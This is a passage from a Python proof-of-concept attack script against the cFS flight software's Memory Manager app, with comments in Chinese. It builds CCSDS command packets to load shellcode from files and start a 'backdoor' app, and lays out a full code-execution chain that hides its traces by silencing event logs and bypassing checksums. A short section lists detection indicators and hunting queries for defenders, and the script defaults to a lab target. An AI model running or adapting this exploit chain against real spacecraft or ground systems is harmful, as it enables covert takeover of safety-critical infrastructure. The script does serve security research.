    for file_path, desc in file_targets:
        print(f"\n  -> LOAD_FROM_FILE path='{file_path}'")
        print(f"     ({desc})")

        payload = build_load_from_file_payload(file_path)
        pkt = build_ccsds_cmd(mid, MM_LOAD_MEM_FROM_FILE_CC, payload)

        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
        print(f"  [i] 此封包若 {file_path} 存在則 MM 會執行載入")

        load_result = {
            "file_path": file_path,
            "description": desc,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "sent": False,  # 預設不實際傳送（需要 --exec-load 旗標）
        }

        if args.exec_load:
            pre_size = get_evs_log_size(args.cfs_container)
            send_udp(args.cfs_host, args.ci_port, pkt,
                     verbose=args.verbose,
                     label=f"MM_LOAD_FROM_FILE {file_path}")
            time.sleep(0.5)
            post_size = get_evs_log_size(args.cfs_container)
            load_result["sent"] = True
            load_result["log_delta"] = post_size - pre_size
            if post_size > pre_size:
                print(f"  [+] EVS 回應 delta={post_size-pre_size}B")
        else:
            print(f"  [i] 未傳送（使用 --exec-load 啟用實際傳送）")

        load_results.append(load_result)

    # Document the complete RCE chain
    rce_chain = {
        "step1": "POC-30 CFDP 雙向後門 → 上傳 shellcode 至 /cf/implant.bin",
        "step2": "MM LOAD_MEM_FROM_FILE /cf/implant.bin → shellcode 複製至目標 RAM 位址",
        "step3": "MM POKE function_pointer_addr = shellcode_addr → 植入執行路徑",
        "step4": "觸發條件（timer / command / SCH_LAB scheduled table） → RCE",
        "step5": "POC-25 EVS Silent + POC-29 CS Bypass → 隱藏所有痕跡",
        "mitre": "T1059 + T1565.001",
        "sparta": "EX-0001.01",
    }

    results["phase_f"] = {
        "file_targets": len(file_targets),
        "results": load_results,
        "rce_chain": rce_chain,
    }

    print("\n  [Phase F] 完整 RCE 鏈：")
    for k, v in rce_chain.items():
        if k != "mitre" and k != "sparta":
            print(f"    {k}: {v}")
    print(f"\n  [Phase F] 完成：記錄 {len(file_targets)} 個檔案路徑的 LOAD 封包")


# ─────────────────────────────────────────────
# Phase G — Fallback: ES_START_APP chain for MM deployment
# ─────────────────────────────────────────────

def phase_g_fallback_doc(args, results: dict) -> None:
    """
    Document the ES_START_APP chain to dynamically load MM when not deployed.

    CFE_ES_CMD_MID = 0x1806
    ES_START_APP_CC = 4

    ES_StartApp Payload (CFE_ES_StartAppCmd_Payload_t):
      char AppFileName[OS_MAX_PATH_LEN=64]   — path to .so/.slf
      char AppEntryPoint[OS_MAX_API_LEN=20]  — entry function name
      char Application[OS_MAX_API_LEN=20]   — app name in cFS table
      uint16 Priority                        — task priority
      uint32 StackSize                       — stack in bytes
      uint16 ExceptionAction                 — 0=restart, 1=terminate
    Total = 64+20+20+2+4+2 = 112 bytes + 2 padding = 114 → pad to 116

    This phase generates the ES_START_APP packet to load MM from /cf/mm_app.so.
    Combined with CFDP (POC-30) upload of mm_app.so, this gives
    on-demand MM deployment.
    """
    print("\n[Phase G] Fallback — ES_START_APP 動態載入 MM 文件")
    print("=" * 60)
    print("  場景：目標 mission 未部署 MM，但攻擊者可：")
    print("  1. 透過 CFDP 上傳 mm_app.so 至 /cf/")
    print("  2. ES_START_APP 動態載入 → MM 開始運行")
    print("  3. 接著執行 Phase B~F 所有攻擊")

    CFE_ES_CMD_MID  = 0x1806
    ES_START_APP_CC = 4

    OS_MAX_PATH_LEN = 64
    OS_MAX_API_LEN  = 20

    def build_es_start_app(app_file: str, entry_point: str, app_name: str,
                           priority: int = 70, stack_size: int = 16384,
                           exc_action: int = 0) -> bytes:
        """Build ES_StartApp payload (116 bytes)."""
        fname = app_file.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")
        entry = entry_point.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")
        name  = app_name.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")
        # priority(uint16) + stack(uint32) + exc_action(uint16)
        tail = struct.pack("<HIH", priority, stack_size, exc_action)
        payload = fname + entry + name + tail
        # Pad to even length if needed
        if len(payload) % 2:
            payload += b"\x00"
        return payload

    start_app_scenarios = [
        ("/cf/mm_app.so",    "MM_AppMain", "MM",      70, 16384, 0,
         "標準 MM App 載入"),
        ("/cf/mm_app.elf",   "MM_AppMain", "MM",      70, 16384, 0,
         "ELF 格式（部分 RTOS target）"),
        ("/cf/backdoor.so",  "BD_Main",    "BACKDOOR",200, 8192, 0,
         "任意 App 後門載入（APT 終極目標）"),
    ]

    doc_results = []
    for app_file, entry, app_name, pri, stk, exc, desc in start_app_scenarios:
        payload = build_es_start_app(app_file, entry, app_name, pri, stk, exc)
        pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_START_APP_CC, payload)

        print(f"\n  -> ES_START_APP: {app_name} @ {app_file}")
        print(f"     ({desc})")
        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")

        doc_results.append({
            "app_file": app_file,
            "entry_point": entry,
            "app_name": app_name,
            "priority": pri,
            "stack_size": stk,
            "description": desc,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
        })

    results["phase_g"] = {
        "cfE_es_cmd_mid": hex(CFE_ES_CMD_MID),
        "es_start_app_cc": ES_START_APP_CC,
        "scenarios": doc_results,
        "note": (
            "結合 POC-30 CFDP 上傳：攻擊者可在 MM 未部署時動態安裝 MM，"
            "達到完整 R/W 原語"
        ),
    }
    print(f"\n  [Phase G] 完成：記錄 {len(start_app_scenarios)} 個 ES_START_APP 場景")


# ─────────────────────────────────────────────
# Detection IoC summary
# ─────────────────────────────────────────────

def summarize_detection(results: dict) -> dict:
    """
    Generate IoC (Indicator of Compromise) summary for blue team.
    Cross-references with POC-25 EVS Silent Mode detection bypass.
    """
    iocs = {
        "network": [
            {
                "type": "CCSDS UDP",
                "description": "MM_CMD_MID = 0x1888 UDP dst=1234",
                "apid_filter": "APID = (0x1888 & 0x07FF) = 0x088",
                "sigma_rule": "CFS-MM-001",
            },
            {
                "type": "EVS event",
                "description": "MM_PEEK_INF_EID / MM_POKE_INF_EID in cfe_evs.log",
                "bypass": "POC-25 DISABLE_APP_EVENT_TYPE MM → IoC 消失",
            },
        ],
        "host": [
            {
                "type": "EVS log pattern",
                "description": "strings cfe_evs.log | grep 'MM Peek\\|MM Poke\\|MM Dump'",
                "bypass": "POC-25 + CLEAR_LOG → log 抹除",
            },
        ],
        "hunting_queries": [
            "docker exec <cfs> strings /ram/cfe_evs.log | grep -iE 'mm (peek|poke|dump|fill)'",
            "tshark -r capture.pcap -Y 'udp.dstport==1234 && (data[0]==0x18 && data[1]==0x88)'",
            "docker exec <cfs> strings /ram/cfe_evs.log | grep -c 'MM_' | compare baseline",
        ],
        "evs_eids": {
            "MM_PEEK_INF_EID":        "每次 PEEK 觸發 — 大量 PEEK = 掃描行為",
            "MM_POKE_INF_EID":        "每次 POKE 觸發",
            "MM_DUMP_EVENT_INF_EID":  "每次 DUMP_IN_EVENT 觸發",
            "MM_LOAD_FILE_INF_EID":   "每次 LOAD_FROM_FILE 觸發 (高危)",
            "MM_SYM_LOOKUP_INF_EID":  "每次 LOOKUP_SYM 觸發",
        },
        "evs_silence_bypass": (
            "若攻擊者先執行 POC-25 (EVS Silent Mode)，所有上述 EVS EID 均被屏蔽。"
            "唯一剩餘偵測向量：pcap APID 過濾 + 記憶體狀態 diff（需 pre-attack baseline）。"
        ),
    }
    return iocs


# ─────────────────────────────────────────────
# Result output
# ─────────────────────────────────────────────

def save_results(results: dict, out_dir: str) -> str:
    os.makedirs(out_dir, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%S")
    out_path = os.path.join(out_dir, f"poc_26_result_{ts}.json")
    with open(out_path, "w", encoding="utf-8") as f:
        json.dump(results, f, indent=2, ensure_ascii=False, default=str)
    return out_path


def print_summary(results: dict, mm_active: bool) -> None:
    print("\n" + "=" * 60)
    print("  POC-26 (CS-08) 執行摘要")
    print("=" * 60)

    status_icon = "★" if mm_active else "○"
    print(f"  MM App 狀態: {status_icon} {'已部署（攻擊有效）' if mm_active else '未部署（Draco 預設）— 封包已記錄'}")
    print(f"  使用 MID: {results.get('phase_a', {}).get('active_mid', '?')}")

    for phase in ["b", "c", "d", "e", "f", "g"]:
        pdata = results.get(f"phase_{phase}", {})
        if pdata:
            phase_names = {
                "b": "LOOKUP_SYM",
                "c": "PEEK (任意讀)",
                "d": "POKE (任意寫)",
                "e": "DUMP_IN_EVENT (covert)",
                "f": "LOAD_FROM_FILE (RCE prep)",
                "g": "ES_START_APP fallback",
            }
            print(f"  Phase {phase.upper()} {phase_names[phase]}: 完成")

    print("\n  威脅等級: ★★★★★ (APT 最高)")
    print("  前置條件: 無漏洞需求 — MM 完全按設計運作")
    print("  對應 IOC: EVS MM_PEEK/POKE/DUMP EID（可被 POC-25 屏蔽）")
    print("\n  後續攻擊鏈:")
    print("    POC-27 (CS-15): CDS Implant — 用 POKE 寫入持久儲存")
    print("    POC-28 (CS-13): ES_START_APP RCE — 結合 MM+ES 完成代碼執行")
    print("    POC-29 (CS-18): CS Bypass — POKE .text + RECOMPUTE_BASELINE")
    print("    POC-30 (CS-21): CFDP 後門 — 結合 LOAD_FROM_FILE 完整 RCE")
    print("=" * 60)


# ─────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────

def parse_args():
    p = argparse.ArgumentParser(
        description="POC-26 (CS-08): cFS MM Arbitrary R/W",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
使用範例:
  # 標準執行（探測 + 記錄所有封包）
  python3 poc_26_mm_arbitrary_rw.py

  # 指定 cFS 主機 + 容器名
  python3 poc_26_mm_arbitrary_rw.py --cfs-host 127.0.0.1 --cfs-container openc3-operator

  # 自訂 MM MID（某些 mission 使用 0x188C）
  python3 poc_26_mm_arbitrary_rw.py --mm-mid 0x188C

  # 自訂 POKE 目標（進階，需要知道目標地址）
  python3 poc_26_mm_arbitrary_rw.py --poke-addr 0x00602000 --poke-value 0xDEADBEEF

  # 啟用記憶體掃描模擬（T-050 RAM Exfil）
  python3 poc_26_mm_arbitrary_rw.py --mem-walk --walk-start 0x400000 --walk-end 0x410000

  # Aggressive 模式（完整 APT 鏈，lab only）
  python3 poc_26_mm_arbitrary_rw.py --aggressive

  # 不還原（為了後續 POC-27 繼續使用 POKE 狀態）
  python3 poc_26_mm_arbitrary_rw.py --no-restore

  # 僅產出封包文件（不連接目標）
  python3 poc_26_mm_arbitrary_rw.py --dry-run
        """,
    )

    # Network
    p.add_argument("--cfs-host",      default="127.0.0.1",
                   help="cFS 主機 IP (default: 127.0.0.1)")
    p.add_argument("--ci-port",       type=int, default=CI_LAB_PORT,
                   help=f"CI_LAB UDP port (default: {CI_LAB_PORT})")
    p.add_argument("--cfs-container", default="openc3-operator",
                   help="cFS Docker 容器名稱 (default: openc3-operator)")

    # MM config
    p.add_argument("--mm-mid",        type=lambda x: int(x, 0),
                   default=MM_CMD_MID_DEFAULT,
                   help=f"MM_CMD_MID (default: {hex(MM_CMD_MID_DEFAULT)})")

    # Phase control
    p.add_argument("--skip-audit",    action="store_true",
                   help="跳過 Phase A（假設 MM 已確認部署）")
    p.add_argument("--skip-sym",      action="store_true",
                   help="跳過 Phase B LOOKUP_SYM")
    p.add_argument("--skip-peek",     action="store_true",
                   help="跳過 Phase C PEEK")
    p.add_argument("--skip-poke",     action="store_true",
                   help="跳過 Phase D POKE")
    p.add_argument("--skip-dump",     action="store_true",
                   help="跳過 Phase E DUMP_IN_EVENT")
    p.add_argument("--skip-load",     action="store_true",
                   help="跳過 Phase F LOAD_FROM_FILE")
    p.add_argument("--skip-fallback", action="store_true",
                   help="跳過 Phase G ES_START_APP 文件")

    # PEEK options
    p.add_argument("--peek-direct",   action="store_true",
                   help="Phase C 包含直接位址 PEEK 示範")
    p.add_argument("--mem-walk",      action="store_true",
                   help="Phase C 啟用連續記憶體掃描")
    p.add_argument("--walk-start",    type=lambda x: int(x, 0),
                   default=0x00400000,
                   help="記憶體掃描起始位址 (default: 0x400000)")
    p.add_argument("--walk-end",      type=lambda x: int(x, 0),
                   default=0x00410000,
                   help="記憶體掃描結束位址 (default: 0x410000)")
    p.add_argument("--walk-step",     type=lambda x: int(x, 0),
                   default=32,
                   help="掃描步進 bytes (default: 32)")

    # POKE options
    p.add_argument("--poke-addr",     type=lambda x: int(x, 0),
                   default=None,
                   help="自訂 POKE 目標位址（hex 或 decimal）")
    p.add_argument("--poke-value",    type=lambda x: int(x, 0),
                   default=0x00000000,
                   help="自訂 POKE 寫入值 (default: 0)")

    # LOAD options
    p.add_argument("--exec-load",     action="store_true",
                   help="Phase F 實際傳送 LOAD_FROM_FILE 封包（需謹慎）")

    # Mode flags
    p.add_argument("--aggressive",    action="store_true",
                   help="Aggressive 模式：包含 EVS bypass POKE + 更多目標")
    p.add_argument("--no-restore",    action="store_true",
                   help="不還原（為後續 PoC 保留 POKE 狀態）")
    p.add_argument("--dry-run",       action="store_true",
                   help="不實際傳送封包，僅產出封包文件")
    p.add_argument("--verbose",       action="store_true",
                   help="詳細輸出")

    # Output
    p.add_argument("--output",        default="poc_results",
                   help="結果輸出目錄 (default: poc_results)")

    return p.parse_args()


# ─────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────

def main():
    args = parse_args()

    # Dry-run mode: redirect UDP sends to /dev/null
    if args.dry_run:
        print("[DRY RUN] 不實際傳送封包，僅產出封包文件")
        import unittest.mock as mock
        original_send = send_udp

        def dry_send(host, port, pkt, verbose=True, label=""):
            print(f"    [DRY→{host}:{port}] {label} ({len(pkt)}B) "
                  f"hex={pkt[:16].hex()}... [NOT SENT]")

        # Monkey-patch
        import poc_26_mm_arbitrary_rw as _self
        _self.send_udp = dry_send

    print("=" * 60)
    print("  POC-26 (CS-08): cFS MM 任意位址讀寫")
    print("  MITRE: T1059 / T1027 / T1565.001 / T1003")
    print("  SPARTA: EX-0001.01 / EXF-0008")
    print(f"  目標: {args.cfs_host}:{args.ci_port} "
          f"(container: {args.cfs_container})")
    print(f"  MM_CMD_MID: {hex(args.mm_mid)}")
    print(f"  模式: {'DRY RUN' if args.dry_run else '實際執行'}"
          f"{'+ AGGRESSIVE' if args.aggressive else ''}")
    print("=" * 60)

    # Default MID attribute (will be updated by Phase A)
    args._active_mid = args.mm_mid
    args._mm_active  = False

    results = {
        "poc_id":      "POC-26",
        "finding_id":  "CS-08",
        "timestamp":   datetime.now(timezone.utc).isoformat(),
        "target":      f"{args.cfs_host}:{args.ci_port}",
        "mm_mid":      hex(args.mm_mid),
        "mode": {
            "dry_run":    args.dry_run,
            "aggressive": args.aggressive,
            "mem_walk":   args.mem_walk,
        },
    }

    # ── Phase A: Audit ──
    if not args.skip_audit:
        mm_active = phase_a_audit(args, results)
    else:
        mm_active = True
        args._mm_active = True
        print("\n[Phase A] 跳過（--skip-audit）— 假設 MM 已部署")
        results["phase_a"] = {"skipped": True, "assumed_active": True}

    # ── Phase B: LOOKUP_SYM ──
    if not args.skip_sym:
        phase_b_lookup_sym(args, results)
    else:
        results["phase_b"] = {"skipped": True}

    # ── Phase C: PEEK ──
    if not args.skip_peek:
        phase_c_peek(args, results)
    else:
        results["phase_c"] = {"skipped": True}

    # ── Phase D: POKE ──
    if not args.skip_poke:
        phase_d_poke(args, results)
    else:
        results["phase_d"] = {"skipped": True}

    # ── Phase E: DUMP_IN_EVENT ──
    if not args.skip_dump:
        phase_e_dump_in_event(args, results)
    else:
        results["phase_e"] = {"skipped": True}

    # ── Phase F: LOAD_MEM_FROM_FILE ──
    if not args.skip_load:
        phase_f_load_from_file(args, results)
    else:
        results["phase_f"] = {"skipped": True}

    # ── Phase G: Fallback ES_START_APP doc ──
    if not args.skip_fallback:
        phase_g_fallback_doc(args, results)
    else:
        results["phase_g"] = {"skipped": True}

    # ── IoC Summary ──
    results["iocs"] = summarize_detection(results)

    # ── Save Results ──
    out_path = save_results(results, args.output)
    print(f"\n[+] 結果已儲存: {out_path}")

    # ── Print Summary ──
    print_summary(results, args._mm_active)

    # Return non-zero if MM is active (indicates successful attack confirmation)
    sys.exit(0 if not args._mm_active else 2)


if __name__ == "__main__":
    main()
